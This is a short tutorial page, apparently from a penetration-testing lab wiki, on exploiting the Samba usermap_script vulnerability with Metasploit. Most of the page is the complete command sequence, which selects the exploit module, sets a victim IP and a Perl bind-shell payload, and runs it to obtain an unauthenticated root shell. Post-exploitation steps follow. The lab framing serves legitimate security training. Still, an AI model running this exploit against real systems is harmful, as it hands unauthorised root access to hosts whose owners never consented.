# Samba usermap remote command execution

## Pre requisites
[Metasploit](metasploit)
## Intro
This exploits a vulnerability that runs before the user gets authenticated and allows arbitrary command execution giving us a root shell.

## Activity

Samba usermap_script
--------------------

    search samba
    use exploit/multi/samba/usermap_script
    info
    services -S samba
    set RHOST LINUX_VICTIM_IP
    show payloads
    set payload cmd/unix/bind_perl
    exploit

try some bash commands `whoami`,`pwd`,`ls`

ctrl z to make it a background session

## Extensions
[Meterpreter Shell Upgrade](meterpreter-shell-upgrade)
